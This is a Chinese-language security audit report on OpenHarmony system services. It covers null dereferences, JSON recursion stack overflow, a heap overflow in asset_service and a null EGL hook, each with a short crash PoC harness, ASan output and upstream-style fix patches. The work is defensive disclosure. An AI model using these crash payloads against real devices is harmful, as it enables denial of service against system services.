并在 `YuvP010ToRGB10` / `YuvP010ToYuv` 的 `YCRCB_P010` 分支分配前调用；同时在 `NV12P010ToNV21P010SoftDecode` 入口校验 `uvStride*uvHeight >= uvOffset/2`，拒绝不自洽的平面元数据。补丁见 `cases/image_framework_p010_budget_wrap/patch.diff`（镜像 `patches/image_framework_p010_budget_wrap.patch`）。

---

## insight-intent-query-type-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime（AbilityManagerService / InsightIntent） |
| 源码文件 | services/abilitymgr/src/insight_intent/insight_intent_execute_manager.cpp |
| 关键行号 | `CheckAndUpdateQueryEntityParam` L1601-1635；`CheckEntityQueryable` L1637-1687（L1647 byProperty 判空、L1667 all 分支、L1672 `parameters_->KeySet()`）；`GenerateQueryEntityWant` L1718 |
| CVE 编号 | （新发现；快照缺失的上游修复 `7cdf147c`） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H` = 4.4） |
| 评级依据 | queryType 仅 JS 侧校验；非 JS 直接 IPC 传未知 queryType 且 parameters_=nullptr，绕过仅针对 byProperty 的判空，在 L1672 解引用空指针使 AMS 崩溃。需通过 CheckCallerPermission（PR:H） |

```cpp
// CheckAndUpdateQueryEntityParam L1604-1615：权限/判空后直接 AddRecord，未校验 queryType_
if (callerToken == nullptr || param == nullptr) { ... }
...
// CheckEntityQueryable L1647 / L1667 / L1672
if (queryEntityParam.queryType_.compare("byProperty") == 0 && queryEntityParam.parameters_ == nullptr) {
    return nullptr;                                        // 只覆盖 byProperty
}
...
if (queryEntityParam.queryType_.compare("all") == 0) {    // 只处理 all
    return std::make_shared<...>(entity);
}
bool found = true;
auto queryKeys = queryEntityParam.parameters_->KeySet();   // 其它 queryType：空指针解引用
```

### 2. 漏洞详细描述

`QueryEntityInfo` IPC（`AbilityManagerStub::QueryEntityInner` L4748-4767 直接从 Parcel 读取 `InsightIntentQueryParam`）→ `AbilityManagerService::QueryEntityInfo` L16728 → `CheckAndUpdateQueryEntityParam`（L16755）→ `GenerateQueryEntityWant`（L16763）→ `CheckEntityQueryable`（L1718）。`queryEntityParam_.queryType_` 是调用方随 Parcel 传入的任意字符串，JS 侧校验为 `all`/`byProperty` 并不能约束非 JS 直接 IPC 调用者（shell、具 EXECUTE_INSIGHT_INTENT 权限的系统应用或系统 SA）。

`CheckEntityQueryable` 的空指针保护只针对 `queryType == "byProperty"`（L1647），后续只特判 `"all"`（L1667）；传入任何其它字符串时，若 `parameters_` 为 nullptr，执行到 L1672 `queryEntityParam.parameters_->KeySet()` 即空指针解引用，AMS 进程崩溃。触发只需 `className` 命中 intentInfo 中一个 queryable 实体（`parentClassName == "insightIntent.AppIntentEntity"`）。

**前置条件（如实说明）**：调用需通过 `CheckCallerPermission()`——shell、匹配同一 bundle 的系统应用、或持有 `EXECUTE_INSIGHT_INTENT` 权限的系统应用；目标 intent 需含 queryable 实体。故按 PR:H 计 4.4，不主张第三方普通应用可直接触发；危险面是系统服务对非 JS 直接 IPC 输入缺少白名单校验。

**与上游时间线**：本地检出快照为 2026-12-10 01:22；上游 `7cdf147c`（2026-12-13 17:18，MR !21270）在 `CheckAndUpdateQueryEntityParam` 增加 `queryType` 仅允许 `all`/`byProperty` 的白名单并在其它取值返回 `ERR_INVALID_VALUE`，gitcode master `9e413b4d`（2026-12-16）已含该修复。

### 3. PoC 源代码

```c
/* 等价 harness：CheckEntityQueryable（L1637-1687）逐字 */
AppExecFwk::InsightIntentQueryEntityParam param;
param.queryType_ = "invalid";   /* 非 JS 直接 IPC 传入未知类型 */
param.parameters_ = nullptr;
mgr.CheckEntityQueryable(intentInfo, "com.example.TestEntity", param);  /* L1672 空指针解引用 */
```

完整驱动见 `cases/insight_intent_query_type_null_deref/poc.c`（C++ 源）；脚本 `tools/harness/repro/query_entity_type/build.sh`。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [run] trigger queryType=invalid parameters_=(nil) className=com.example.TestEntity
         ==670==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000010
         The signal is caused by a READ memory access. Hint: address points to the zero page.
           #3 OHOS::AppExecFwk::WantParams::KeySet ... shim.h:49
           #4 InsightIntentExecuteManager::CheckEntityQueryable extracted.inc:38（= 源 L1672）
         trigger_exit=1
control: [run] control queryType=all parameters_=(nil) -> returned entity, control_exit=0
```

**层级为「等价 harness」**：`CheckEntityQueryable` 逐字取自本地修复前文件；其余结构按原头文件字段复刻（`isQueryable()`、`KeySet()` 返回 `std::set`），日志宏为空桩。`CheckCallerPermission`/`AddRecord`/`IntentDbCache` 未在 harness 内执行，属外部前置条件；未在设备/服务上运行。

### 4. 影响分析

- **影响模块**：`foundation/ability/ability_runtime` 的 AMS / InsightIntent 子系统。
- **影响功能**：AMS 的 `QueryEntityInfo` 事务；任何未捕获的 SIGSEGV 使 ability manager 进程（system_server）崩溃重启，期间应用启动/生命周期调用不可用。
- **影响版本**：v7.0-Release（af53a61a，2026-12-11）在位；v4.1 / v5.0 无文件、v5.1 / v6.0 未引入 QueryEntity 特性 → not_affected；gitcode master（9e413b4d）已含 `7cdf147c` 修复；本地 2026-12-10 01:22 检出在位。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（4.4）。确定的空指针解引用与服务崩溃；需 shell 或具权限系统应用（PR:H）。

### 5. 修复建议

按上游 `7cdf147c` 在 `CheckAndUpdateQueryEntityParam` 的判空之后增加白名单：

```cpp
const std::string &queryType = param->queryEntityParam_.queryType_;
if (queryType.compare("all") != 0 && queryType.compare("byProperty") != 0) {
    TAG_LOGE(AAFwkTag::INTENT, "invalid queryType: %{public}s", queryType.c_str());
    return ERR_INVALID_VALUE;
}
```

并在 `CheckEntityQueryable` 中对所有非 `all` 分支统一判 `parameters_` 非空作防御纵深。补丁见 `cases/insight_intent_query_type_null_deref/patch.diff`（镜像 `patches/insight_intent_query_type_null_deref.patch`）。

---

## bundle-router-map-deep-copy-stack-overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework（BundleManagerService / bundlemgr） |
| 源码文件 | services/bundlemgr/src/bundle_parser.cpp |
| 关键行号 | `CheckRouterData` L634-652；`ParseRouterArray` L654-697（L662 parse、L671 值拷贝 routerMap、L686 from_json、L687-689 customData 先 dump 后判长度） |
| CVE 编号 | （新发现；快照缺失的上游加固 87847710 / MR !12628） |
| CWE 分类 | CWE-674（不受控递归 → 栈耗尽） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | L671 按值拷贝 routerMap 子树使 nlohmann::json 逐层递归，2000 层嵌套在 128KB 线程栈耗尽栈致 bundlemgr 崩溃；同函数 customData 先 dump 后判长（控制字符转义约 20 倍放大且递归）。需经安装/共享 HSP 链路送入恶意 profile（PR:L） |

```cpp
    nlohmann::json jsonBuf = nlohmann::json::parse(jsonString, nullptr, false, true);  // 662
    ...
    nlohmann::json routerJson = jsonBuf.at(ROUTER_MAP);      // 671 值拷贝整棵 routerMap 子树
    if (!routerJson.is_array()) { ... }
    ...
        if (object.find(ROUTER_ITEM_KEY_CUSTOM_DATA) != object.end()) {          // 687
            if (object[ROUTER_ITEM_KEY_CUSTOM_DATA].dump().size() <= DATA_MAX_LENGTH) {  // 688 先 dump
                routerItem.customData = object[ROUTER_ITEM_KEY_CUSTOM_DATA].dump();      // 689 再 dump
```

### 2. 漏洞详细描述

`BundleParser::ParseRouterArray` 解析 HAP 的 routerMap profile。L671 把 `jsonBuf.at(ROUTER_MAP)` 的返回值**按值**初始化一个新的 `nlohmann::json`，深拷贝整棵 routerMap 子树。`nlohmann::json` 的拷贝构造（以及析构、容器复制）按嵌套层数递归，攻击者只需把 routerMap 写成深层嵌套（如 2000 层数组），在 128KB 线程栈上就会栈耗尽（ASan `stack-overflow`），SIGSEGV 落在 bundlemgr 服务进程，导致路由表相关安装/查询与 bundle 管理服务崩溃重启。

同一函数 L687-689 还存在次生问题：`customData` 先调用 `dump()` 再比较长度 `<= 4096`。`dump()` 递归且会对控制字符转义膨胀（`\u0001` 每个 6 字节，约 20 倍内存放大），超深/超大子树在检查前就消耗栈/内存；上游同一提交把两步合并为迭代式深度/长度下界前置校验（`BundleUtil::IsJsonNestedWithinDepth` 深度上限 1000、`BundleUtil::IsJsonDumpWithinLength` 长度 4096，dump 后再精确比较）。

**输入来源与调用链**：routerMap profile 字符串来自 HAP 包内 module.json / router map 资源。`BundleDataMgr::InsertRouterInfo`（bundle_data_mgr.cpp:5077-5092）通过 `GetJsonProfileByExtractor` 读出后原样写入路由 RDB；读取时 `RouterDataStorageRdb::GetRouterInfo`（router_data_storage_rdb.cpp:137,188）把该字符串交给 `ParseRouterArray`；另一路 `BundleDataMgr::GetRouterInfoForSharedBundle`（bundle_data_mgr.cpp:5030）直接对共享 HSP 的 profile 调用 `ParseRouterArray`。

**前置条件（如实说明）**：需要把恶意 profile 随 HAP 进入安装/路由存储，或作为共享 HSP 依赖被解析（系统安装器、shell、应用市场安装链路或共享包依赖）；本机未做设备端完整安装链路触发，也不主张普通三方应用可直接调用 `ParseRouterArray`。按 CWE-674、Medium 5.5 计。

**与上游时间线**：本地文件 mtime 为 2026-12-10 01:21；上游 `87847710`（2026-12-14 12:05，MR !12628）合并 `ParseRouterArray` 加固；gitcode master `907747dd`（2026-12-15）已含 `FillRouterItemCustomData`（L131）、const 引用（L695）与 `BundleUtil` 迭代校验；v4.1 未引入该特性，v5.0/v5.1/v6.0/v7.0 均仍为旧代码，本地快照因此处于修复前。

### 3. PoC 源代码

```c
/* 等价 harness：bundle_parser.cpp L634-697 逐字；128KB 线程栈 */
std::string payload = "{\"routerMap\":" + std::string(2000, '[') + "1" +
                      std::string(2000, ']') + "}";
/* 先在 128KB 栈线程 nlohmann::json::parse(payload) 成功（discarded=0），
   再调用 BundleParser::ParseRouterArray(payload, routerArray) → L671 值拷贝递归栈溢出 */
```

完整驱动见 `cases/bundle_router_map_deep_copy_stack_overflow/poc.c`（C++ 源）；脚本 `tools/harness/repro/router_map_depth/build.sh`。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [probe] nlohmann::json::parse on 128KB stack ... ok discarded=0
         [run] trigger BundleParser::ParseRouterArray(payload=4015 bytes)
         AddressSanitizer:DEADLYSIGNAL
         ERROR: AddressSanitizer: stack-overflow on address 0x7e4934edfbf0 (T1)
         SUMMARY: AddressSanitizer: stack-overflow
         trigger_exit=1
control: [run] control BundleParser::ParseRouterArray(payload=55 bytes)
         [run] ParseRouterArray returned 0 routerArray.size=1 customData={"k":"v"}
         [run] control PASS
         control_exit=0
```

**层级为「等价 harness」**：`CheckRouterData`/`ParseRouterArray` 逐字取自本地修复前文件；`nlohmann::json` 为树内真实 3.12.0 单头文件；`shim.h` 按原头文件复刻 `RouterItem`、`from_json` 字符串字段、错误码与空日志宏。线程栈显式设为 128KB（与上游说明一致）。未在设备/服务上运行安装链路。

### 4. 影响分析

- **影响模块**：`foundation/bundlemanager/bundle_framework` 的 bundlemgr（BundleManagerService）。
- **影响功能**：HAP 路由表 profile 解析（安装/读取路由表、`GET_BUNDLE_INFO_WITH_ROUTER_MAP`、共享 HSP 路由查询）；未捕获的栈溢出使 bundlemgr 进程崩溃重启，安装与包信息查询受影响。
- **影响版本**：v5.0 / v5.1 / v6.0 / v7.0 均为旧代码 → affected；v4.1 无 `ParseRouterArray`/routerMap 逻辑 → not_affected；gitcode master（907747dd）已含 `87847710` 修复；本地 2026-12-10 01:21 快照在位。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的栈耗尽崩溃（等价 ASan 实测），触发需把恶意 profile 送达解析路径（PR:L）；同提交另修的 customData 先 dump 后判长可放大内存/递归深度。

### 5. 修复建议

按上游 `87847710` / MR !12628：

```cpp
// L671：引用而不是值拷贝；CheckRouterData 参数同步改 const 引用
const nlohmann::json &routerJson = jsonBuf.at(ROUTER_MAP);
```

并在处理 `customData` 前使用迭代式 `BundleUtil::IsJsonNestedWithinDepth`（深度上限 1000）与
`BundleUtil::IsJsonDumpWithinLength`（长度上限 4096）拒绝超深/超长子树，`dump()` 后再精确比较长度；
`FillRouterItemCustomData` 抽为 helper 避免重复 dump。补丁见
`cases/bundle_router_map_deep_copy_stack_overflow/patch.diff`（镜像 `patches/bundle_router_map_deep_copy_stack_overflow.patch`，含 `bundle_parser.cpp` 的 const 引用最小修复）。

---

## asset-group-ids-overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/security/asset（asset_service 资产存储系统服务） |
| 源码文件 | services/asset/os_dependency/src/bms_wrapper.cpp；调用方 services/asset/core_service/src/lib.rs |
| 关键行号 | `ProcessGroupIds` L213-228（L216 循环、L217-220 memcpy_s 读 blob[i]、L223 写 blob[i].size）；Rust `construct_group_calling_infos` lib.rs:378-407（L381 `for _i in 0..512`、L388-390 size=512、L392 调 FFI）；BMS 解析 `application_info.cpp:1518-1519`、`json_util.h:65-79`（上限 2048） |
| CVE 编号 | （新发现；快照缺失的上游修复 7ca53ef3） |
| CWE 分类 | CWE-787（越界写）/ CWE-125（越界读） |
| 严重程度 | High（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` = 7.1） |
| 评级依据 | Rust 调用方只预分配 512 项 `MutAssetBlob`（8192B），C++ `ProcessGroupIds` 对 BMS 返回的 `assetAccessGroups`（HAP profile 字段，最多 2048 项）不校验容量直接索引 `blob[i]`；应用声明 600–2048 组可在特权 asset_service 进程越界读写堆，ASan 已实测 heap-buffer-overflow |

```cpp
// bms_wrapper.cpp L213-228
int32_t ProcessGroupIds(AssetGroupInfo &assetGroupInfo, MutAssetBlobArrayChangeable *groupIds)
{
    size_t i = 0;
    for (const std::string &groupId : assetGroupInfo.assetAccessGroups) {   // 最多 2048 项
        if (memcpy_s(groupIds->blob[i].data, groupIds->blob[i].size,          // i>=512 越界（L217）
            groupId.c_str(), groupId.size()) != EOK) { ... }
        groupIds->blob[i].size = groupId.size();                              // L223 越界写
        i++;
    }
    groupIds->size = i;
    return ASSET_SUCCESS;
}
```
```rust
// services/asset/core_service/src/lib.rs:378-392
for _i in 0..512 { ... }                                   // 仅分配 512 项 MutAssetBlob
let mut the_group_ids = MutAssetBlobArrayChangeable { size: 512, blobs: ... };
GetCallingHapGroups(uid, &mut the_group_ids, &mut the_developer_id);
```

### 2. 漏洞详细描述

asset_service 通过 `RssSaExtension` 预加载扩展为应用预建数据库时，调用
`on_preload_extension`（lib.rs:421-447）→ `construct_group_calling_infos`
（lib.rs:378-407）。后者固定预分配 512 个 `MutAssetBlob`（每个 data 指向 128B 缓冲区），
把 `size = 512` 传给 FFI `GetCallingHapGroups`（lib.rs:375）。C++ 侧
`GetCallingHapGroups` 向 BMS 取 `AssetGroupInfo`（`BundleDataMgr::GetAssetGroupsInfo`，
bundle_data_mgr.cpp:4803-4824 直接返回 `innerBundleInfo.GetAssetAccessGroups()`），再调用
`ProcessGroupIds`。

`ProcessGroupIds`（L213-228）按 `assetGroupInfo.assetAccessGroups` 的元素数循环，以 `i`
直接索引 `groupIds->blob[i]`，全程未比较 `i` 与容量 `groupIds->size`（512）。
`assetAccessGroups` 来自 HAP app profile 的 JSON 数组（application_info.cpp:1518-1519），
通用数组解析上限为 `Constants::MAX_JSON_ARRAY_LENGTH = 2048`（json_util.h:65-79、
bundle_constants.h:187），没有 512 上限。因此恶意应用在 profile 声明 600（最大 2048）个
`assetAccessGroups`，当 asset_service 为其 uid 执行预加载扩展时，i=512 起越过 512 项
（8192B）堆数组：L217 实参求值首先发生 `blob[512].size/data` 越界读；随后 `memcpy_s`
以越界读出的 data/size 作为目标，L223 `groupIds->blob[i].size = groupId.size()` 为越界写，
在特权 asset_service 进程中造成堆破坏 / 崩溃（系统服务 DoS，进一步可能利用堆写）。

**前置条件（如实说明）**：需安装带有 >512 个 `assetAccessGroups` 的 HAP，并触发
asset_service 的 `RssSaExtension` 预加载扩展（应用启动/预加载链路）；未做设备端完整
安装+预加载验证，也未将越界写进一步做成可控利用。按 CWE-787/125、High 7.1 计。

**与上游时间线**：本地文件 mtime 2026-12-10 01:21；上游 `7ca53ef3`（2026-12-12 09:01，
`fix asset AI alerts`）在 `ProcessGroupIds` 入口增加 `capacity = groupIds->size` 与
`i >= capacity` 检查，并在 `bms_wrapper.h` 增加 `ASSET_MAX_GROUP_ID_COUNT 512`、Rust 改用
`MAX_GROUP_ID_COUNT`；gitcode master `993336e4`（2026-12-15）已含修复。
v7.0-Release（d9f1df5c，2026-08-08）旧代码在位；v4.1/v5.0/v5.1/v6.0 资产仓无该特性。

### 3. PoC 源代码

```c
/* 等价 harness：bms_wrapper.cpp ProcessGroupIds L213-228 逐字；按 Rust 侧分配 512 项 */
AssetGroupInfo info;
for (uint32_t i = 0; i < 600; ++i) info.assetAccessGroups.push_back("asset_group_" + std::to_string(i));
std::vector<Asset_Blob> blobs(512);              /* 8192B，对应 Rust 512×MutAssetBlob */
MutAssetBlobArrayChangeable groupIds {512, blobs.data()};
ProcessGroupIds(info, &groupIds);                /* i=512 越界访问 blob[512].size */
```

完整驱动见 `cases/asset_group_ids_overflow/poc.c`（C++ 源）；脚本 `tools/harness/repro/asset_group_ids_overflow/build.sh`。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [run] trigger assetAccessGroups=600 groupIds.capacity=512
         AddressSanitizer: ERROR: heap-buffer-overflow on address 0x525000004900
         READ of size 4 at 0x525000004900 thread T0
           #0 ProcessGroupIds ... extracted.inc:10 (= 源 L217 blob[512].size)
         0x525000004900 is located 0 bytes after 8192-byte region [0x525000002900,0x525000004900)
         SUMMARY: AddressSanitizer: heap-buffer-overflow
         trigger_exit=1
control: [run] control assetAccessGroups=3 groupIds.capacity=512
         [run] ProcessGroupIds returned 0 groupIds.size=3
         [run] control PASS
         control_exit=0
```

**层级为「等价 harness」**：`ProcessGroupIds` 逐字取自本地修复前文件；`Asset_Blob` /
`MutAssetBlobArrayChangeable` / `AssetGroupInfo` 按原头文件字段复刻，512 项堆数组按
Rust 调用方实际容量构造，`memcpy_s` 复刻 `destMax < count` 拒绝语义。未运行完整 Rust
asset_service；ASan 首个故障为越界读（`blob[512].size`），L223 写与 `memcpy_s` 写入同样越界。

### 4. 影响分析

- **影响模块**：`base/security/asset` 的 asset_service 系统 SA（`libasset` / Rust core_service + C++ os_dependency）。
- **影响功能**：应用预加载/资产访问时的调用方信息构造（`GetCallingHapGroups`），以及基于 assetAccessGroups 的资产访问控制。
- **影响版本**：v7.0-Release（d9f1df5c）旧代码在位 → affected；v4.1/v5.0/v5.1/v6.0 无 `GetCallingHapGroups`/`ProcessGroupIds` 特性 → not_affected；gitcode master（993336e4）已含 `7ca53ef3` 修复；本地 2026-12-10 01:21 快照在位。见 `IMPACT_MATRIX.md`。
- **严重程度**：High（7.1）。特权系统 SA 中由跨进程 HAP profile 触发的堆越界读写；控制组数量（最多 2048）与内容，可致堆破坏/服务崩溃。

### 5. 修复建议

按上游 `7ca53ef3`：

```cpp
int32_t ProcessGroupIds(AssetGroupInfo &assetGroupInfo, MutAssetBlobArrayChangeable *groupIds)
{
    uint32_t capacity = groupIds->size;
    size_t i = 0;
    for (const std::string &groupId : assetGroupInfo.assetAccessGroups) {
        if (i >= capacity) {
            LOGE("[FATAL]The group id count %{public}zu exceeds the buffer capacity %{public}u",
                assetGroupInfo.assetAccessGroups.size(), capacity);
            return ASSET_OUT_OF_MEMORY;
        }
        ...
```

同时在 `bms_wrapper.h` 与 Rust 侧共享常量 `ASSET_MAX_GROUP_ID_COUNT` / `MAX_GROUP_ID_COUNT = 512`，
并校验 `GetCallingHapGroups` 入参非空（null groupIds/developerId 返回 ASSET_INVALID_ARGUMENT）。
补丁见 `cases/asset_group_ids_overflow/patch.diff`（镜像 `patches/asset_group_ids_overflow.patch`）。

---

## egl-mesa-null-hook

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/graphic/graphic_2d（opengl_wrapper / libEGL 分发层） |
| 源码文件 | frameworks/opengl_wrapper/src/EGL/egl.cpp；frameworks/opengl_wrapper/src/EGL/egl_wrapper_loader.cpp |
| 关键行号 | `egl.cpp` L20-48（OPENGL_WRAPPER_ENABLE_GL4 下 CALL_HOOK_API/CALL_HOOK_API_RET 的 mesa 分支无判空）、L74-79（HOOK_API_ENTRY 生成 79 个入口）；`egl_hook_entries.in:148-149`（eglCreateImageKHR）；`egl_wrapper_loader.cpp:50-84`（LoadEgl 将缺失入口存 nullptr，L79）、L150-173（useMesa 加载 mesa EGL）；`egl_core.cpp:34-44,130`（useMesa 条件） |
| CVE 编号 | （新发现；快照缺失的上游加固 9c208058） |
| CWE 分类 | CWE-476（空指针解引用/空函数指针调用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:N/A:H` = 4.7） |
| 评级依据 | GL4 构建下 mesa 分发宏直接调用 `gWrapperHook.egl.api(...)` 不判空，而 LoadEgl 会把驱动未导出的 EGL 入口存为 nullptr；调用该入口即跳转空函数指针（ASan pc=0x0 SEGV）。需 GL-to-VK/mesa 配置及驱动缺入口（AC:H），影响为调用进程崩溃（A:H），未证明跨进程/代码执行 |

```cpp
// egl.cpp L20-48（OPENGL_WRAPPER_ENABLE_GL4）
#define CALL_HOOK_API_RET(api, ...)                                     \
    do {                                                                \
        bool eglCoreInitRet = OHOS::EglCoreInit();                      \
        if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {             \
            return OHOS::gWrapperHook.egl.api(__VA_ARGS__);             \  // 未判空
        } else if (eglCoreInitRet && OHOS::CheckEglWrapperApi(#api)) {  \
            return OHOS::gWrapperHook.wrapper.api(__VA_ARGS__);         \
        } ...
// egl_wrapper_loader.cpp L70-79（LoadEgl）
FunctionPointerType func = (FunctionPointerType)dlsym(dlEglHandle_, name);
if (func == nullptr) { func = getProcAddr(name); if (func == nullptr) { ... } }
*current++ = func;     // 缺失入口写入 nullptr
```

### 2. 漏洞详细描述

`OPENGL_WRAPPER_ENABLE_GL4` 构建（BUILD.gn:33/281）启用 mesa/GL-to-VK 路径。`EglCoreInit`
（egl_core.cpp:130）在 `CheckIfEnableOpengl()` 为真时设置 `gWrapperHook.useMesa=true` 并
`Load(&gWrapperHook)`；`LoadVendorDriver` 在 `useMesa` 时调用
`LoadEgl(LIB_EGL_MESA_NAME, &table->egl)`。`LoadEgl`（egl_wrapper_loader.cpp:50-84）对
`gEglApiNames` 每个入口先 `dlsym` 再 `eglGetProcAddress`，若都找不到则保留 `func=nullptr`
并写入分发表（L79）。

egl.cpp L22-48 的 `CALL_HOOK_API` / `CALL_HOOK_API_RET` 在
`eglCoreInitRet && OHOS::gWrapperHook.useMesa` 成立时直接执行
`OHOS::gWrapperHook.egl.api(...)`，没有检查槽位是否为空。因此 mesa 驱动未导出的任意
EGL 入口（例如可选扩展 `eglCreateImageKHR`，egl_hook_entries.in:148-149 生成）被调用时，
生成函数经宏展开 `call *0`，CPU 跳到 0 地址 SIGSEGV（pc=0x0）。

**前置条件（如实说明）**：需设备/环境满足 `NEED_OPENGL=1` 与
`const.graphic.gl_to_vk_support=true`（`CheckIfEnableOpengl`，egl_core.cpp:34-44），且 mesa
EGL 驱动缺少被调入口；调用发生在链接/加载该 EGL wrapper 的进程内（调用进程自身崩溃；
未在真实 GL-to-VK 设备上验证跨进程影响）。按 CWE-476、Medium 4.7 计。

**与上游时间线**：本地 egl.cpp mtime 2026-12-10 01:23；上游 `9c208058`（2026-12-15 16:21）
在 mesa 分支前置 `if (OHOS::gWrapperHook.egl.api)`，空时记录日志并返回 0；gitcode master
`fca40fb5` 的 egl.cpp（7588B）已含两处守卫。v6.0（7d7c436d）与 v7.0（4694cb8d）为旧代码；
v4.1/v5.0/v5.1 无该 mesa 分支。

### 3. PoC 源代码

```c
/* 等价 harness：egl.cpp L20-72 宏 + L74-80 入口生成 + egl_hook_entries.in 79 入口逐字 */
OHOS::gWrapperHook.useMesa = true;
OHOS::gWrapperHook.egl.eglCreateImageKHR = nullptr;  /* LoadEgl 对缺失入口的存储结果 */
eglCreateImageKHR(nullptr, nullptr, 0, nullptr, nullptr);  /* 宏 return gWrapperHook.egl.api(...) */
```

完整驱动见 `cases/egl_mesa_null_hook/poc.c`（C++ 源）；脚本 `tools/harness/repro/egl_mesa_null_hook/build.sh`。

**运行结果（2026-12-16，等价 ASan harness）**：

```
trigger: [run] trigger useMesa=1 eglCreateImageKHR=(nil)
         AddressSanitizer: SEGV on unknown address 0x000000000000
         (pc 0x000000000000 bp 0x7ffd3fbd3990 sp 0x7ffd3fbd3948 T0)
         #0 0x0  (<unknown module>)
         #1 main ... harness.cpp:53（eglCreateImageKHR 调用）
         trigger_exit=1
control: [run] control useMesa=1 eglCreateImageKHR=0x585bff5e9fc9
         [run] stub mesa eglCreateImageKHR invoked
         [run] eglCreateImageKHR returned 0x1234
         [run] control PASS
         control_exit=0
```

**层级为「等价 harness」**：宏与全部 79 个 `egl_hook_entries.in` 入口逐字取自本地修复前
文件；`shim.h` 按 `egl_defs.h` 复刻分发表结构（槽位默认 nullptr），`EglCoreInit()` 恒真；
useMesa 与空槽位由 harness 直接设置以模拟 LoadEgl 结果。未在真实 GL-to-VK 设备上运行。

### 4. 影响分析

- **影响模块**：`foundation/graphic/graphic_2d` 的 opengl_wrapper（libEGL 分发层）。
- **影响功能**：GL-to-VK/mesa 路径下所有经 wrapper 导出的 EGL API 调用；调用驱动未导出的入口时跳空函数指针崩溃。
- **影响版本**：v6.0-Release（7d7c436d，6902B）与 v7.0-Release（4694cb8d，6996B）L20-40 旧宏在位 → affected；v4.1/v5.0/v5.1 无 `OPENGL_WRAPPER_ENABLE_GL4`/`useMesa` 分支 → not_affected；master（fca40fb5）已含 `9c208058` 守卫；本地 2026-12-10 01:23 快照在位。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（4.7）。空函数指针调用导致调用进程崩溃；触发受 GL-to-VK/mesa 配置与驱动缺失入口限制（AC:H）。

### 5. 修复建议

按上游 `9c208058` 在两个宏的 mesa 分支调用前判空：

```cpp
if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {
    if (OHOS::gWrapperHook.egl.api) {
        return OHOS::gWrapperHook.egl.api(__VA_ARGS__);   // CALL_HOOK_API 为无 return 调用
    }
    WLOGE("%{public}s is invalid.", #api);
    return 0;
} else if (...)
```

与 GL stub 宏和 wrapper Impl 的判空语义保持一致；可另在 LoadEgl 记录未解析入口名单便于诊断。
补丁见 `cases/egl_mesa_null_hook/patch.diff`（镜像 `patches/egl_mesa_null_hook.patch`）。

---

## image-cj-props-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（CJ 图像 FFI 库 libcj_image_ffi.z.so） |
| 源码文件 | frameworks/kits/cj/src/image_ffi.cpp |
| 关键行号 | `FfiImageImageSourceImplGetImageProperties` L695-717（L704-706 `keyStrArray.push_back(key.head[i])`）；`FfiImageImageSourceImplGetImagePropertiesV2` L719-755（L730-732 `emplace_back(key.head[i])`）；`FfiImageImageSourceImplModifyImageProperties` L757-775（L766-772 key/value 两段循环） |
| CVE 编号 | （新发现；master 08b939bc 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | CJ FFI 导出入口以 `key.size` 为循环边界直接解引用 `key.head[i]`，未校验 `head` 是否为空；合法 ImageSource id 下传入 `CArrString{head=NULL,size>0}` 即空指针解引用（真库 SIGSEGV，image_ffi.cpp:705，run_exit=139），影响限调用进程 |

```cpp
    // image_ffi.cpp L703-706（GetImageProperties；V2/Modify 同形）
    std::vector<std::string> keyStrArray;
    for (int64_t i = 0; i < key.size; i++) {
        keyStrArray.push_back(key.head[i]);     // key.head == nullptr 时解引用空地址
    }
```

### 2. 漏洞详细描述

`libcj_image_ffi.z.so` 导出三个图像属性入口：`FfiImageImageSourceImplGetImageProperties`（L695）、`FfiImageImageSourceImplGetImagePropertiesV2`（L719）与 `FfiImageImageSourceImplModifyImageProperties`（L757）。三者在 `FFIData::GetData<ImageSourceImpl>(id)` 成功后，直接按调用方传入的 `CArrString{char** head; int64_t size;}` 以 `size` 为边界循环访问 `head[i]`，没有任何 `size > 0 && head == nullptr` 的校验；`ModifyImageProperties` 对 `key` 与 `value` 各有一组同形循环。

真库复现：先调用公开 FFI 导出 `FfiOHOSCreateImageSourceByPath` 打开任意有效图片（1x1 PNG，返回 id=1、errCode=0），再调用 `FfiImageImageSourceImplGetImageProperties(id, {head=nullptr,size=1}, &value)`，在 L705 解引用空指针触发 SIGSEGV。`GetImagePropertiesV2` 与 `ModifyImageProperties` 的循环未单独触发，但代码形态相同，修复需一并覆盖。

**前置条件（如实说明）**：`CArrString` 由 CJ 调用方填充，正常 ArkTS 编译器生成的数组 head 非空；此缺陷属于 FFI 边界对畸形结构的信任问题（与本案族 UDMF/IPC/KV 等 CJ 数组 head 未判空同类），需直接以畸形 `CArrString` 调用 FFI 导出。影响限于调用进程，按 CWE-476、Medium 5.5 计。

**上游状态**：本地 2026-12-10 快照与各分支（v5.1/v6.0/v7.0）均无 head 判空；2026-12-16 复核 gitcode master 08b939bc（2026-12-15）仍无判空（L704-706），该缺陷未见上游修复，修复建议见本报告补丁。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_cj_props_null_head/poc.c） */
uint32_t err = 0;
